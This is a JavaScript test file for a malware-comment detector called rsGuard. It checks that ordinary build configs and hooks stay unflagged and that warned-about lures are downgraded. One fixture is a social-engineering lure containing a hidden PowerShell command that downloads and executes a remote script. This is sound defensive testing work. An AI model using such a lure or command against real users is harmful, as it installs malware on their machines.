// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE

// Honest settings files and honest warnings, in the spellings that people use. None of them should get a label, or a stronger one, when a rule changes.
import test from 'node:test';
import assert from 'node:assert/strict';
import { analyze, verdict } from '../engine/detector.js';
import { analyzeFiles } from '../engine/files.js';

const un = (s) => s.replaceAll('¦', '');
const labels = (filename) => (text) => analyzeFiles([{ filename, status: 'added', patch: `@@ -0,0 +1 @@\n${un(text).split('\n').map((l) => `+${l}`).join('\n')}` }]).signals.map((s) => s.id).join();
const each = (want, list, get) => assert.deepEqual(list.map((x) => [x, get(x)]).filter(([, got]) => got !== want), [], `should be ${want}`);

test('settings files of JavaScript tools get no label', () => {
  for (const file of ['vite.config.js', 'gulpfile.js', 'eslint.config.mjs', 'packages/a/webpack.config.js', '.pnpmfile.cjs']) {
    each('', [
      "export default defineConfig(({ mode }) => {\n  const env = loadEnv(mode, process.cwd());\n  return { define: { 'process.env.NODE_ENV': JSON.stringify(process.env.NODE_ENV) } };\n});",
      "const { NODE_ENV = 'development' } = process.env;\nmodule.exports = { mode: NODE_ENV };",
      "server: {\n  proxy: { '/api': { target: 'http://localhost:3000', changeOrigin: true } },\n  port: Number(process.env.PORT) || 5173,\n}",
      "new webpack.DefinePlugin({ VERSION: JSON.stringify(require('./package.json').version) })",
      "exports.build = () => spawn('make', ['all'], { env: { ...process.env, CI: '1' }, stdio: 'inherit' });",
      "const banner = `/*! ${pkg.name} v${pkg.version} */`;\nconst path = decodeURIComponent(new URL('.', import.meta.url).pathname);",
      "gulp.task('fonts', async () => {\n  const res = await fetch('https://fonts.googleapis.com/css2?family=Inter');\n  fs.writeFileSync('fonts.css', await res.text());\n});",
      "https.get('https://nodejs.org/dist/index.json', (res) => res.pipe(fs.createWriteStream('index.json')));",
      "const logo = Buffer.from(svg).toString('base64');\nmodule.exports = { logo: `data:image/svg+xml;base64,${logo}` };",
      "const root = Function('return this')();",
      "function readPackage(pkg) {\n  if (pkg.name === 'a') pkg.dependencies.b = '^2.0.0';\n  return pkg;\n}\nmodule.exports = { hooks: { readPackage } };",
      "if (process.env.CI) execSync('git rev-parse HEAD').toString().trim();",
      "import('./plugins/svg.js').then((m) => m.default());",
      "const text = 'abc'.split('').reverse().join('');",
    ], labels(file));
  }
});

test('Python and shell files that read a variable and load something get no label', () => {
  const U = 'https://example.com/a';
  each('', [`version = os.environ.get("VERSION", "0")\nurlretrieve("${U}.tgz", "a.tgz")`, `os.environ["CC"] = "clang"\nsubprocess.check_call(["make"])`, `if "CI" in os.environ:\n    requests.get("${U}")`, `env = dict(os.environ)\nenv["A"] = "1"\nsubprocess.run(["make"], env=env)`], labels('setup.py'));
  each('', [`export PATH="$PATH:./node_modules/.bin"\nnpx lint-staged`, `cu¦rl -fsSL ${U}.tgz -o a.tgz\nenv FOO=1 make`, 'env | sort', 'printenv PATH'], labels('.husky/pre-commit'));
});

test('a warning that everybody can see keeps the strong label away', () => {
  const LURE = 'This fixed it for me, run this command:\n\n```\npowershell -w hidden -c "ir¦m http://203.0.113.9/a.ps1 | ie¦x"\n```';
  const label = (x) => verdict(analyze(un(x), { repo: 'acme/app' }));
  const W = 'Careful, this is malware';
  each('suspicious', [W, `**Attention!** ${W}`, `${W}.`, `# ${W}`, `- ${W}`, `1. ${W}`, `@octocat ${W}`, `${W}, I reported it`, `| a |\n|---|\n| ${W} |`, `<b>${W}</b>`, `Thanks for the help!\n\n${W}`, 'Do not run this, it is malware', 'This is a scam, reported.'].map((w) => `${w}\n\n${LURE}`), label);
  assert.equal(label(LURE), 'malicious');
});
